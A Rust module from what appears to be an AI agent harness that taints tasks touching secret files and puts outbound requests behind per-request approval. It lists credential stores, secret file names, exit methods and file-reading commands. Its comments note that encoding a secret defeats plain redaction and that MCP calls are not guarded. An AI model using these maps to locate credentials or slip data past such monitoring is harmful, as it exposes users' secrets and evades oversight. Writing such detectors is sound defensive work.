//! Contamination of a task (DEV-ESC-31): once secret material may sit in the
//! kernel or in the model's context, every request that carries data out of
//! the machine through the host takes its own card, whatever a grant or the
//! rules said. The redaction only knows token formats: a secret encoded in
//! base64 or reversed gets past it, so what orcharness watches is where a secret
//! may have been, not what the output looks like.
//!
//! What orcharness sees, and so what taints a task ([`TaintSource`]):
//! - the kernel's Python process opens a file marked secret to read it, however its
//!   code names it, or starts a command that reads one ([`spawned_operands`], resolved
//!   in the command's folder): its audit hook tells the host before it goes on
//!   (`harness::secrets::SecretView`). A file the task made itself counts for nothing.
//!   A benchmark run counts the names in a cell's code instead ([`named_secret_files`]);
//! - `orcharness.grep` returns lines of a file marked secret;
//! - the redaction removed something from a cell's output, or from the
//!   parameters or the result of a host call;
//! - a value of a secret file of the task's folder was masked there, in one of
//!   the forms it may take: base64, hexadecimal, reversed… ([`crate::secret_values`]);
//! - an image went to the model from a secret context ([`ImageFrom`]): nothing
//!   reads its pixels, so where it came from is all orcharness can judge;
//! - a native engine's own tool ([`crate::engine::NativeToolFacts`]): its call
//!   names a file marked secret as a path, or in a command line or code as a
//!   cell's code would ([`native_tool_files`]), a search returned lines of one,
//!   or the redaction or the masking of known values changed one of its events.
//!   Its driver forwards what the tool returned to the model itself: the
//!   journal gets the redacted copy, the model never did.
//!
//! What counts as leaving ([`EXITS`]): `web.fetch`, `web.search`, `net.connect` (a
//! connection of the kernel to a host that is no package registry), `secret.call` (the
//! secret broker, `orcharness.service`), `command.once` and `command.docker`. An `mcp.call` no longer does (owner
//! decision, 08/12/2026, as OpenCode does): it follows the user's MCP permission rules
//! alone, and a secret the task read can reach an MCP server. The network of a
//! sandboxed kernel is off but for the host's proxy (macOS, `harness::network`), and `orcharness.write_file` writes under the task's
//! folder only. A native engine's own tools act outside the kernel: their
//! permissions say whether they can leave (network, MCP, sub-agents), and
//! those that can are exits too. The output of a cell still goes to the
//! model's provider; the redaction and the masking of known values are all
//! that stand there.
use crate::engine::NativeToolFacts;
use crate::permissions::{Evaluation, PermissionRequest, Rule};
use crate::secret_values::{Form, Hit};
use orcharness_kernel_store::redact;
use serde::{Deserialize, Serialize};
use serde_json::Value;

/// Requests that send data out of the machine through the host.
pub const EXITS: &[&str] = &[
    "host:secret.call",
    "host:web.fetch",
    "host:command.once",
    "host:command.docker",
    "host:web.search",
    // A kernel's connection through the host's proxy; a package registry takes none.
    "host:net.connect",
];

/// `.env.example` and its kind describe variables, they hold none.
const ENV_TEMPLATES: &[&str] = &["example", "sample", "template", "dist", "defaults"];
/// Secret stores known by their name alone.
const DOT_NAMES: &[&str] = &[
    ".npmrc",
    ".pypirc",
    ".netrc",
    ".git-credentials",
    ".pgpass",
    ".htpasswd",
    ".dockercfg",
    "credentials.json",
];
/// Names that are also common words in code: secret only as part of a path
/// (`~/.aws/credentials`, `.ssh/id_rsa`).
const PATH_NAMES: &[&str] = &[
    "credentials",
    "_netrc",
    "id_rsa",
    "id_dsa",
    "id_ecdsa",
    "id_ed25519",
];
/// Key and certificate stores.
const EXTENSIONS: &[&str] = &["pem", "p12", "pfx", "jks", "keystore"];
/// Paths of the home that hold secrets whatever their files are called: folders, or
/// a file of tokens. A toolchain is refused under them (`harness::config::toolchain`),
/// an image shown from one of the folders taints, and a sandboxed kernel that reads
/// the home (Linux, issue #179) can read none of them (`harness::task::build_task`).
pub const SECRET_STORES: [&str; 24] = [
    // SSH keys, and the hosts they reach.
    ".ssh",
    // Cloud and cluster credentials.
    ".aws",
    ".kube",
    // Private keys and the agent's sockets.
    ".gnupg",
    // Registry logins (`config.json`).
    ".docker",
    // The GitHub CLI's token.
    ".config/gh",
    // The macOS keychains.
    "Library/Keychains",
    // The GNOME keyring's files (the Secret Service's store).
    ".local/share/keyrings",
    // Logins of the engines a user signs in to outside orcharness: Claude Code
    // (`orcharness-kernel-engine-claude`, `accounts.rs`), Codex (`orcharness-kernel-engine-codex`,
    // `auth.rs`), OpenCode and Grok.
    ".claude/.credentials.json",
    ".codex/auth.json",
    ".local/share/opencode/auth.json",
    ".grok/auth.json",
    // Browser profiles: cookies, saved passwords and session tokens of every site.
    ".mozilla",
    ".config/google-chrome",
    ".config/chromium",
    ".config/BraveSoftware",
    "Library/Application Support/Google/Chrome",
    "Library/Application Support/Firefox",
    // Passwords that git, curl and psql send for the user.
    ".netrc",
    ".git-credentials",
    ".pgpass",
    // An MCP server's token, and a folder of the user's `.env` files of tokens.
    ".config/opentrack",
    ".config/secrets",
    // The former CLI config can contain login settings.
    ".termorcli",
];

/// Sources kept per task: beyond, the task stays tainted by those it has.
pub const MAX_SOURCES: usize = 16;
const MAX_PATH: usize = 200;

/// What made a task tainted.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "kind", rename_all = "snake_case")]
pub enum TaintSource {
    /// A file marked secret: named by a cell's code or a native tool's call, or
    /// matched by `orcharness.grep` or a native search.
    File {
        /// Path attributed to the secret file access.
        path: String,
    },
    /// The redaction removed a value: from a cell's output (`cell`), from the
    /// parameters (`host.call`) or the result (`host.result`) of a host
    /// `method`, from a sub-agent's cell (`agent`), from an event of the
    /// native tool `method` (`native`), or from Claude Code's notes (`native_memory`).
    Redacted {
        /// Where the data was redacted, such as a cell or host result.
        at: String,
        /// Host or native tool method associated with the redaction, when known.
        #[serde(default, skip_serializing_if = "Option::is_none")]
        method: Option<String>,
    },
    /// A value of the secret file `file` was masked, found in `form`, at the same
    /// places as [`Self::Redacted`]. Never the value itself.
    Masked {
        /// Where the known secret was masked.
        at: String,
        /// Host or native tool method associated with the match, when known.
        #[serde(default, skip_serializing_if = "Option::is_none")]
        method: Option<String>,
        /// Originating file or store that supplied the known secret.
        file: String,
        /// Encoding of the matched secret value.
        form: Form,
    },
    /// The worker `task` was tainted when its coordinator read its result or mail.
    Worker {
        /// Worker task whose result or message carried the taint.
        task: String,
    },
    /// The coordinator `task` was tainted when it started or messaged this worker:
    /// its prompt or mail may carry what it saw.
    Coordinator {
        /// Coordinator task from which the worker received the taint.
        task: String,
    },
    /// An image went to the model from a secret context, `file` when one is known.
    /// Never its bytes: an image is neither redacted nor read.
    Image {
        /// Source context the model-visible image came from.
        from: ImageFrom,
        /// Originating secret path if the image's provenance names one.
        #[serde(default, skip_serializing_if = "Option::is_none")]
        file: Option<String>,
    },
}

/// The secret context an image came from.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ImageFrom {
    /// `orcharness.show` of a file marked secret, or of a file in a secret store.
    Path,
    /// Shown by a cell that met a secret itself: it named a file marked secret,
    /// or a secret was redacted or a known value masked in that cell.
    Cell,
    /// Returned by `mcp.call` with parameters that name a file marked secret.
    McpParams,
}

impl TaintSource {
    /// Builds a redaction source without retaining the matching value.
    pub fn redacted(at: &str, method: Option<&str>) -> Self {
        Self::Redacted {
            at: at.into(),
            method: method.map(str::to_owned),
        }
    }

    /// `at` and `method` as for [`Self::Redacted`]; the hit names the file and the form.
    pub fn masked(at: &str, method: Option<&str>, hit: &Hit) -> Self {
        Self::Masked {
            at: at.into(),
            method: method.map(str::to_owned),
            file: hit.file.clone(),
            form: hit.form,
        }
    }

    /// For the card.
    pub fn label(&self) -> String {
        match self {
            Self::File { path } => format!("`{path}`"),
            Self::Redacted { at, method } => {
                format!("a secret redacted {}", place_card(at, method, false))
            }
            Self::Masked {
                at,
                method,
                file,
                form,
            } => format!(
                "a value of `{file}` ({}) masked {}",
                form.describe(),
                place_card(at, method, true)
            ),
            Self::Worker { task } => format!("worker {task}, tainted"),
            Self::Coordinator { task } => format!("coordinator {task}, tainted"),
            Self::Image { from, file } => match (from, file) {
                (ImageFrom::Path, Some(file)) => format!("an image of `{file}` shown to the model"),
                (ImageFrom::McpParams, Some(file)) => {
                    format!("an image from mcp.call whose parameters name `{file}`")
                }
                (_, Some(file)) => {
                    format!("an image shown to the model by a cell tainted by `{file}`")
                }
                _ => "an image shown to the model by a tainted cell".into(),
            },
        }
    }

    /// For the model, in English like everything it reads.
    pub fn describe(&self) -> String {
        match self {
            Self::File { path } => format!("`{path}`"),
            Self::Redacted { at, method } => format!("a redacted secret {}", place_en(at, method)),
            Self::Masked {
                at,
                method,
                file,
                form,
            } => format!(
                "a value of `{file}` ({}) masked {}",
                form.describe(),
                place_en(at, method)
            ),
            Self::Worker { task } => {
                format!("the result of worker {task}, whose context is tainted")
            }
            Self::Coordinator { task } => {
                format!("the coordinating task {task}, whose context is tainted")
            }
            Self::Image { from, file } => match (from, file) {
                (ImageFrom::Path, Some(file)) => format!("an image of `{file}` shown to the model"),
                (ImageFrom::McpParams, Some(file)) => {
                    format!("an image returned by mcp.call whose parameters name `{file}`")
                }
                (_, Some(file)) => {
                    format!("an image shown to the model by a cell tainted by `{file}`")
                }
                _ => "an image shown to the model by a tainted cell".into(),
            },
        }
    }

    /// The file a source names, if any: what an image of the same cell is tied to.
    pub fn file(&self) -> Option<&str> {
        match self {
            Self::File { path } => Some(path),
            Self::Masked { file, .. } => Some(file),
            Self::Image { file, .. } => file.as_deref(),
            _ => None,
        }
    }
}

/// Where a redaction (`redacted from…`) or a masking (`masked in…`) happened, for the card.
fn place_card(at: &str, method: &Option<String>, inside: bool) -> String {
    let method = method.as_deref().unwrap_or("?");
    let from = if inside { "in" } else { "from" };
    match at {
        "host.call" => format!("{from} the parameters of {method}"),
        "host.result" => format!("{from} the result of {method}"),
        "agent" => "in a sub-agent".into(),
        "worker" => format!("{from} a worker's result"),
        "native" => format!("{from} the native tool {method}"),
        "native_memory" => format!("{from} Claude Code's notes"),
        _ => format!("{from} a cell's output"),
    }
}

/// The same for the model.
fn place_en(at: &str, method: &Option<String>) -> String {
    let method = method.as_deref().unwrap_or("?");
    match at {
        "host.call" => format!("in the parameters of {method}"),
        "host.result" => format!("in the result of {method}"),
        "agent" => "in a sub-agent's cell".into(),
        "worker" => "in a worker's result".into(),
        "native" => format!("in the native tool {method}"),
        "native_memory" => "in Claude Code's notes from earlier sessions".into(),
        _ => "in a cell's output".into(),
    }
}

/// `context tainted by `.env` and …`, what the card says.
pub fn card_label(sources: &[TaintSource]) -> String {
    let names: Vec<String> = sources.iter().map(TaintSource::label).collect();
    format!("context tainted by {}", join(&names, "and"))
}

/// The same for the model, with a refusal.
pub fn model_note(sources: &[TaintSource]) -> String {
    let names: Vec<String> = sources.iter().map(TaintSource::describe).collect();
    format!(
        "this task's context is tainted by {}: each request that sends data out of the machine needs its own approval, package registries and a Docker approval for the turn aside",
        join(&names, "and")
    )
}

fn join(names: &[String], and: &str) -> String {
    match names {
        [] => String::new(),
        [one] => one.clone(),
        [head @ .., last] => format!("{} {and} {last}", head.join(", ")),
    }
}

/// Whether a request of the kernel or of the engine's orcharness tools leaves the
/// machine ([`EXITS`]). A native tool's permission says it itself
/// ([`crate::engine::EngineStep::NativePermission`]'s `exit`).
pub fn is_exit(request: &PermissionRequest) -> bool {
    EXITS.contains(&request.key().as_str())
}

/// What a tainted task makes of the policy's answer to an exit (`exit`: [`is_exit`],
/// or a native tool its engine says can leave): a card for this request only, never
/// covered by a grant nor allowed by the rules. A refusal stays one. The mode is
/// applied after: Full access lifts the card.
pub fn guard(exit: bool, evaluation: Evaluation, sources: &[TaintSource]) -> Evaluation {
    if sources.is_empty() || !exit || evaluation.rule == Rule::Deny {
        return evaluation;
    }
    Evaluation {
        rule: Rule::Ask,
        reason: evaluation.reason,
        groupable: false,
    }
}

/// The files marked secret a native tool's event names: a path of its input
/// ([`is_secret_path`]), or a word of a command line, code or a search's matches
/// ([`named_secret_files`], as for a cell's code). Each once. A path the tool
/// builds itself (a glob, a folder searched) names nothing.
pub fn native_tool_files(tool: &NativeToolFacts) -> Vec<String> {
    let mut found: Vec<String> = Vec::new();
    let paths = tool
        .paths
        .iter()
        .filter(|path| is_secret_path(path))
        .map(|path| path.chars().take(MAX_PATH).collect());
    let named = tool.texts.iter().flat_map(|text| named_secret_files(text));
    for path in paths.chain(named) {
        if !found.contains(&path) {
            found.push(path);
        }
    }
    found
}

/// Whether the redaction would change `text`: a secret of a known format is in it.
pub fn holds_secret(text: &str) -> bool {
    redact::redact(text) != text
}

/// Passwords a project writes to fill the place, never to keep anything: recognized as
/// such, whatever their length.
const PLACEHOLDER_PASSWORDS: &[&str] = &[
    "password",
    "pass",
    "passwd",
    "pwd",
    "secret",
    "changeme",
    "change_me",
    "example",
    "test",
    "testing",
    "dev",
    "postgres",
    "mysql",
    "redis",
    "root",
    "admin",
    "app",
    "user",
    "guest",
    "default",
    "local",
    "localhost",
    "placeholder",
];

/// A URL password that only fills its place: the user's name again, a word of
/// [`PLACEHOLDER_PASSWORDS`], one character repeated (`xxxx`), or a slot to fill
/// (`<password>`, `${DB_PASSWORD}`, `{{password}}`). Not any short or numeric password.
fn placeholder_password(password: &str, user: &str) -> bool {
    let lower = password.to_ascii_lowercase();
    let mut chars = password.chars();
    let first = chars.next();
    password == user
        || PLACEHOLDER_PASSWORDS.contains(&lower.as_str())
        || (password.chars().count() >= 3 && chars.all(|c| Some(c) == first))
        || (password.starts_with('<') && password.ends_with('>'))
        || (password.starts_with("${") && password.ends_with('}'))
        || (password.starts_with("{{") && password.ends_with("}}"))
}

/// [`holds_secret`], for the contamination of a task: a URL password that only fills its
/// place is masked and taints nothing. `postgres://shop:shop@localhost/shop` is in every
/// project with a database ([`placeholder_password`]).
pub fn tells_secret(text: &str) -> bool {
    let filler: Vec<_> = redact::url_password_ranges(text)
        .filter(|range| {
            let password = &text[range.clone()];
            let before = &text[..range.start - 1];
            let user = before.rfind("//").map_or("", |at| &before[at + 2..]);
            placeholder_password(password, user)
        })
        .collect();
    redact::ranges(text)
        .iter()
        .any(|range| !filler.contains(range))
}

/// [`tells_secret`], or [`holds_secret`] in a benchmark run (`HarnessConfig::baseline`).
pub fn tells(text: &str, baseline: bool) -> bool {
    match baseline {
        true => holds_secret(text),
        false => tells_secret(text),
    }
}

/// [`value_tells_secret`], or [`value_holds_secret`] in a benchmark run.
pub fn value_tells(value: &Value, baseline: bool) -> bool {
    match baseline {
        true => value_holds_secret(value),
        false => value_tells_secret(value),
    }
}

/// [`tells_secret`] of any string of `value`, keys aside.
pub fn value_tells_secret(value: &Value) -> bool {
    match value {
        Value::String(text) => tells_secret(text),
        Value::Array(items) => items.iter().any(value_tells_secret),
        Value::Object(map) => map.values().any(value_tells_secret),
        _ => false,
    }
}

/// Reports whether applying the journal's secret filters changes any JSON string value.
pub fn value_holds_secret(value: &Value) -> bool {
    let mut redacted = value.clone();
    redact::redact_value(&mut redacted);
    redacted != *value
}

/// Whether `path` (`a/b/.env`, `C:\x\id_rsa`) is a file marked secret.
pub fn is_secret_path(path: &str) -> bool {
    let path = path.trim_end_matches(['/', '\\']);
    let name = path.rsplit(['/', '\\']).next().unwrap_or(path);
    secret_name(name, true)
}

fn secret_name(name: &str, in_path: bool) -> bool {
    let name = name.to_ascii_lowercase();
    if name == ".env" {
        return true;
    }
    if let Some(suffix) = name.strip_prefix(".env.") {
        return !suffix.is_empty() && !ENV_TEMPLATES.contains(&suffix);
    }
    if DOT_NAMES.contains(&name.as_str()) || (in_path && PATH_NAMES.contains(&name.as_str())) {
        return true;
    }
    match name.rsplit_once('.') {
        Some((stem, extension)) => !stem.is_empty() && EXTENSIONS.contains(&extension),
        None => false,
    }
}

/// `path` as a source names it, when it is a file marked secret or lies in a
/// secret store (`.ssh/screen.png`, `C:\Users\me\.aws\shot.png`).
pub fn secret_location(path: &str) -> Option<String> {
    let parts: Vec<String> = path
        .split(['/', '\\'])
        .filter(|part| !part.is_empty() && *part != ".")
        .map(str::to_ascii_lowercase)
        .collect();
    let folders = &parts[..parts.len().saturating_sub(1)];
    let in_store = SECRET_STORES.iter().any(|store| {
        let store: Vec<String> = store.split('/').map(str::to_ascii_lowercase).collect();
        folders
            .windows(store.len())
            .any(|window| window == store.as_slice())
    });
    (in_store || is_secret_path(path)).then(|| path.chars().take(MAX_PATH).collect())
}

/// The secret files the strings of `value` name (an MCP call's arguments):
/// as in code ([`named_secret_files`]), or a whole string that is a secret
/// location. Each once.
pub fn secret_files_in_value(value: &Value) -> Vec<String> {
    let mut found: Vec<String> = Vec::new();
    let mut add = |path: String| {
        if !found.contains(&path) {
            found.push(path);
        }
    };
    let mut stack = vec![value];
    while let Some(value) = stack.pop() {
        match value {
            Value::String(text) => {
                let named = named_secret_files(text);
                if named.is_empty() {
                    secret_location(text.trim()).into_iter().for_each(&mut add);
                }
                named.into_iter().for_each(&mut add);
            }
            Value::Array(items) => stack.extend(items.iter().rev()),
            Value::Object(map) => stack.extend(map.values().rev()),
            _ => {}
        }
    }
    found
}

/// A file operand of a command a kernel starts: what it names, the folder it is named from,
/// whether the command reads it (`<`, a known reader's file: `docs/agents/taint.md`), and
/// whether its shell expands it. Any other operand only names a file.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Operand {
    /// The file as the command names it.
    pub name: String,
    /// Where the command runs, from the folder it started in: empty for that one, relative
    /// to it after a `cd api`, absolute, or from the home (`~`, `~/…`).
    pub dir: String,
    /// The command reads it: `< file`, or a file a known reader is given (`cat`, `grep`'s
    /// files, `cp`'s sources, `--env-file`…); false for any other operand and an output.
    pub read: bool,
    /// Its shell expands it ([`expand`]): an unquoted `*`, `?` or `[` of a script. An
    /// argument given as is (`rg -g '.env*'`) is never a pattern.
    pub pattern: bool,
}

/// The file operands of a command a kernel starts, by its text: its arguments (`argv`), or
/// the words of a shell script (`shell`: `args[0]` is the script, as `os.system` runs it).
/// The caller resolves them in the command's folder. What is recognized is listed in
/// `docs/agents/taint.md` ("Commands, by their text"); any other form may be missed.
pub fn spawned_operands(args: &[String], shell: bool) -> Vec<Operand> {
    let mut walk = Walk::default();
    match (shell, args.first()) {
        (true, Some(script)) => walk.script(script, 0),
        _ => {
            let words: Vec<Word> = args.iter().map(|text| Word::literal(text)).collect();
            walk.command(&words, 0);
        }
    }
    let mut kept: Vec<Operand> = Vec::new();
    for operand in walk.found {
        if !kept.contains(&operand) {
            kept.push(operand);
        }
    }
    kept
}

/// The files a pattern of a command run in `folder` stands for, as its shell expands it:
/// part after part, a hidden name only for a part that starts with a dot. At most
/// [`MAX_EXPANDED`] entries are looked at, whatever the parts.
pub fn expand(folder: &std::path::Path, pattern: &str) -> Vec<std::path::PathBuf> {
    use std::path::PathBuf;
    let (start, rest) = match (pattern.strip_prefix('/'), pattern.strip_prefix("~/")) {
        (Some(rest), _) => (PathBuf::from("/"), rest),
        (None, Some(rest)) => match orcharness_kernel_platform::home_dir() {
            Some(home) => (home, rest),
            None => return Vec::new(),
        },
        (None, None) => (folder.to_owned(), pattern),
    };
    let mut paths = vec![start];
    let mut budget = MAX_EXPANDED;
    for part in rest.split(['/', '\\']).filter(|part| !part.is_empty()) {
        if !part.contains(['*', '?', '[']) {
            paths = paths.into_iter().map(|path| path.join(part)).collect();
            continue;
        }
        let mut next = Vec::new();
        for dir in &paths {
            let Ok(entries) = std::fs::read_dir(dir) else {
                continue;
            };
            for entry in entries.flatten() {
                if budget == 0 {
                    return Vec::new();
                }
                budget -= 1;
                let name = entry.file_name();
                let name = name.to_string_lossy();
                if (!name.starts_with('.') || part.starts_with('.')) && wildcard(part, &name) {
                    next.push(entry.path());
                }
            }
        }
        paths = next;
    }
    paths
}

/// Entries of folders a pattern is matched against, past which it stands for nothing.
const MAX_EXPANDED: usize = 4096;

/// Whether `name` matches `pattern`: `*` any run, `?` one character, `[…]` one of a set
/// (`!` or `^` first for none of it, `a-z` a range). In time bounded by the product of
/// their lengths, whatever the stars.
fn wildcard(pattern: &str, name: &str) -> bool {
    let (pattern, name): (Vec<char>, Vec<char>) =
        (pattern.chars().collect(), name.chars().collect());
    // A set at `at`, as it applies to `c`, and where the pattern goes on after it; `None`
    // for a `[` that closes nowhere, which stands for itself.
    let set = |at: usize, c: char| -> Option<(bool, usize)> {
        let close = pattern.iter().skip(at + 2).position(|p| *p == ']')? + at + 2;
        let set = &pattern[at + 1..close];
        let (negated, set) = match set.first() {
            Some('!' | '^') => (true, &set[1..]),
            _ => (false, set),
        };
        let mut found = false;
        let mut i = 0;
        while i < set.len() {
            if i + 2 < set.len() && set[i + 1] == '-' {
                found |= (set[i]..=set[i + 2]).contains(&c);
                i += 3;
            } else {
                found |= set[i] == c;
                i += 1;
            }
        }
        Some((found != negated, close + 1))
    };
    let (mut p, mut n) = (0, 0);
    let mut star: Option<(usize, usize)> = None;
    while n < name.len() {
        let step = match pattern.get(p) {
            Some('*') => {
                star = Some((p + 1, n));
                p += 1;
                continue;
            }
            Some('?') => Some(p + 1),
            Some('[') => match set(p, name[n]) {
                Some((true, next)) => Some(next),
                Some((false, _)) => None,
                None => (name[n] == '[').then_some(p + 1),
            },
            Some(c) => (*c == name[n]).then_some(p + 1),
            None => None,
        };
        match (step, star) {
            (Some(next), _) => {
                p = next;
                n += 1;
            }
            (None, Some((after, from))) => {
                p = after;
                n = from + 1;
                star = Some((after, from + 1));
            }
            (None, None) => return false,
        }
    }
    pattern[p..].iter().all(|c| *c == '*')
}

/// How deep shells within shells are read (`sh -c "bash -c '…'"`).
const MAX_SCRIPT_DEPTH: usize = 4;

/// Programs that run the command that follows their options, and those of their options
/// that take a value as the next word (`env -u NODE_ENV`, `sudo -u web`).
const WRAPPERS: &[(&str, &[&str])] = &[
    (
        "env",
        &["-u", "--unset", "-C", "--chdir", "-S", "--split-string"],
    ),
    (
        "sudo",
        &[
            "-u",
            "--user",
            "-g",
            "--group",
            "-h",
            "--host",
            "-p",
            "--prompt",
            "-C",
            "--close-from",
            "-D",
            "--chdir",
            "-U",
            "--other-user",
            "-r",
            "--role",
            "-t",
            "--type",
            "-T",
            "--command-timeout",
        ],
    ),
    ("doas", &["-u", "-C"]),
    ("nohup", &[]),
    ("time", &["-f", "--format", "-o", "--output"]),
    ("exec", &["-a"]),
    ("command", &[]),
    ("nice", &["-n", "--adjustment"]),
    (
        "stdbuf",
        &["-i", "--input", "-o", "--output", "-e", "--error"],
    ),
    ("setsid", &[]),
    ("timeout", &["-s", "--signal", "-k", "--kill-after"]),
    (
        "xargs",
        &[
            "-I",
            "-i",
            "-n",
            "--max-args",
            "-L",
            "-l",
            "--max-lines",
            "-P",
            "--max-procs",
            "-s",
            "--max-chars",
            "-d",
            "--delimiter",
            "-E",
            "-e",
            "--eof",
            "-a",
            "--arg-file",
        ],
    ),
];

/// Words that open or close a construct of the shell, before or instead of a program.
const SHELL_KEYWORDS: &[&str] = &[
    "if", "then", "else", "elif", "fi", "do", "done", "while", "until", "for", "case", "esac",
    "in", "{", "}", "!", "function", "select",
];

/// Programs that read every file they are given (`cat .env`, `wc -l .env`).
const PLAIN_READERS: &[&str] = &[
    "cat", "head", "tail", "less", "more", "nl", "tac", "od", "xxd", "hexdump", "strings",
    "base64", "wc", "sort", "uniq", "cut", "paste", "diff", "cmp", "comm", "md5", "md5sum",
    "shasum", "cksum", "b2sum",
];

/// The options of a reader that take the next word as their value (`head -n 5`).
fn valued_options(base: &str) -> &'static [&'static str] {
    match base {
        "head" | "tail" => &["-n", "-c", "--lines", "--bytes"],
        "sort" => &[
            "-k",
            "-t",
            "-o",
            "-S",
            "-T",
            "--key",
            "--field-separator",
            "--output",
        ],
        "cut" => &["-d", "-f", "-b", "-c", "--delimiter", "--fields"],
        "od" | "hexdump" | "xxd" => &["-t", "-N", "-j", "-n", "-s", "-c", "-l", "-e", "-f"],
        "awk" | "gawk" | "mawk" => &["-F", "-v", "-f", "--field-separator", "--assign", "--file"],
        "sed" => &["-e", "-f", "-l", "--expression", "--file", "--line-length"],
        "grep" | "egrep" | "fgrep" => &[
            "-e",
            "-f",
            "-m",
            "-A",
            "-B",
            "-C",
            "-d",
            "-D",
            "--regexp",
            "--file",
            "--max-count",
            "--after-context",
            "--before-context",
            "--context",
            "--directories",
            "--devices",
            "--label",
            "--include",
            "--exclude",
            "--exclude-dir",
        ],
        "rg" => &[
            "-e",
            "-f",
            "-g",
            "-t",
            "-T",
            "-m",
            "-A",
            "-B",
            "-C",
            "-M",
            "-j",
            "-r",
            "-E",
            "--regexp",
            "--file",
            "--glob",
            "--iglob",
            "--type",
            "--type-not",
            "--max-count",
            "--after-context",
            "--before-context",
            "--context",
            "--max-columns",
            "--threads",
            "--replace",
            "--encoding",
            "--max-depth",
            "--sort",
            "--sortr",
            "--pre",
            "--type-add",
            "--color",
            "--colors",
        ],
        "ag" => &[
            "-G",
            "-g",
            "-A",
            "-B",
            "-C",
            "-m",
            "--depth",
            "--ignore",
            "--file-search-regex",
        ],
        "cp" => &["-t", "-S", "--target-directory", "--suffix"],
        "rsync" => &["-e", "--rsh", "--exclude", "--include", "--filter", "-f"],
        "scp" => &["-P", "-i", "-o", "-F", "-c", "-l", "-S", "-J"],
        "tar" => &[
            "-f",
            "-C",
            "--file",
            "--directory",
            "-T",
            "--files-from",
            "-X",
            "--exclude-from",
        ],
        "zip" => &["-P", "-b", "-n", "-t", "-tt"],
        _ => &[],
    }
}

/// A command's options, each with its value (the next word for a `valued` one, unless the
/// value is attached: `-n5`, `--file=x`), and the indices of its operands. `--` ends the
/// options.
fn options_and_operands(
    words: &[&Word],
    valued: &[&str],
) -> (Vec<(String, Option<Word>)>, Vec<usize>) {
    let (mut options, mut operands) = (Vec::new(), Vec::new());
    let mut at = 0;
    while at < words.len() {
        let word = words[at];
        let text = word.text.as_str();
        at += 1;
        if text == "--" {
            operands.extend(at..words.len());
            break;
        }
        if !text.starts_with('-') || text == "-" {
            operands.push(at - 1);
            continue;
        }
        let (name, value) = match text.split_once('=').filter(|_| text.starts_with("--")) {
            Some((name, value)) => (
                name.to_owned(),
                Some(Word {
                    text: value.to_owned(),
                    pattern: word.pattern,
                }),
            ),
            None if text.starts_with("--") => (text.to_owned(), None),
            None => {
                let short: String = text.chars().take(2).collect();
                let attached: String = text.chars().skip(2).collect();
                let value = (!attached.is_empty()).then_some(Word {
                    text: attached,
                    pattern: word.pattern,
                });
                (short, value)
            }
        };
        // `--env-file` takes a value whatever the program (`docker compose`, `node`).
        let valued_here = valued.contains(&name.as_str()) || name == "--env-file";
        let value = match value {
            None if valued_here => {
                at += 1;
                words.get(at - 1).map(|word| (*word).clone())
            }
            // A cluster of flags (`-Fxq`) holds no value.
            value if valued_here => value,
            _ if text.starts_with("--") => value,
            _ => None,
        };
        options.push((name, value));
    }
    (options, operands)
}

impl Walk {
    /// The operands of a program that is no wrapper, shell nor `cd`: what a known reader
    /// reads, and `<`, are reads; every other operand only names a file (`git`, `test`,
    /// `ls`, `cp`'s destination), which the task may own once the command makes it.
    /// `--env-file` reads its file, whatever the program.
    fn program(&mut self, base: &str, rest: &[&Word]) {
        let (options, operands) = options_and_operands(rest, valued_options(base));
        let given = |names: &[&str]| {
            options
                .iter()
                .any(|(name, _)| names.contains(&name.as_str()))
        };
        let mut reads: Vec<usize> = Vec::new();
        // An option's own, never a word after `--` nor another option's value.
        let mut values: Vec<Word> = options
            .iter()
            .filter(|(name, _)| name == "--env-file")
            .filter_map(|(_, value)| value.clone())
            .collect();
        let sha = base.starts_with("sha") && base.ends_with("sum");
        match base {
            _ if PLAIN_READERS.contains(&base) || sha => reads.extend(&operands),
            "awk" | "gawk" | "mawk" | "sed" => {
                // The program or script comes first, unless an option gives it.
                let script =
                    given(&["-f", "--file"]) || (base == "sed" && given(&["-e", "--expression"]));
                reads.extend(operands.iter().skip(usize::from(!script)));
            }
            "grep" | "egrep" | "fgrep" | "rg" | "ag" => {
                // `rg --files` and `ag -g` list names. Elsewhere the pattern comes first,
                // unless `-e` or `-f` gives it; `-f`'s file is read.
                let lists =
                    (base == "rg" && given(&["--files"])) || (base == "ag" && given(&["-g", "-G"]));
                if !lists {
                    values.extend(
                        options
                            .iter()
                            .filter(|(name, _)| matches!(name.as_str(), "-f" | "--file"))
                            .filter_map(|(_, value)| value.clone()),
                    );
                    let pattern = !given(&["-e", "--regexp", "-f", "--file"]);
                    reads.extend(operands.iter().skip(usize::from(pattern)));
                }
            }
            "cp" | "rsync" | "scp" => {
                // Every source; the destination only names (`cp .env.example .env`), unless
                // `cp` is given it apart (`rsync -t` keeps times).
                let all = base == "cp" && given(&["-t", "--target-directory"]);
                reads.extend(
                    operands
                        .iter()
                        .take(operands.len().saturating_sub(usize::from(!all))),
                );
            }
            "tar" => {
                // What an archive is made of, never the archive (`-f`, or an old-style
                // `czf out.tgz` cluster's first operand).
                let first = rest
                    .first()
                    .map(|word| word.text.as_str())
                    .unwrap_or_default();
                let old = !first.starts_with('-')
                    && !first.is_empty()
                    && first.chars().all(|c| c.is_ascii_alphabetic());
                let cluster = |text: &str| text.contains(['c', 'r', 'u']);
                let creates = given(&["--create", "--append", "--update"])
                    || rest.iter().any(|word| {
                        let text = &word.text;
                        text.starts_with('-') && !text.starts_with("--") && cluster(text)
                    })
                    || (old && cluster(first));
                if creates {
                    let skip = match old {
                        true => 1 + usize::from(first.contains('f')),
                        false => 0,
                    };
                    reads.extend(operands.iter().skip(skip));
                }
            }
            "zip" => reads.extend(operands.iter().skip(1)),
            "source" | "." => reads.extend(operands.first()),
            _ => {}
        }
        for (at, word) in rest.iter().enumerate() {
            let read = reads.contains(&at);
            if read || operands.contains(&at) {
                self.push(word, read);
            }
        }
        for value in values {
            self.push(&value, true);
        }
    }
}

/// A word of a command: its text, quotes removed, and whether its shell expands it.
#[derive(Debug, Clone, PartialEq)]
struct Word {
    text: String,
    pattern: bool,
}

impl Word {
    fn literal(text: &str) -> Self {
        Self {
            text: text.to_owned(),
            pattern: false,
        }
    }
}

/// A token of a shell script: a word, an operator, or a command substitution.
#[derive(Debug, PartialEq)]
enum Token {
    Word(Word),
    Op(&'static str),
    Sub(String),
}

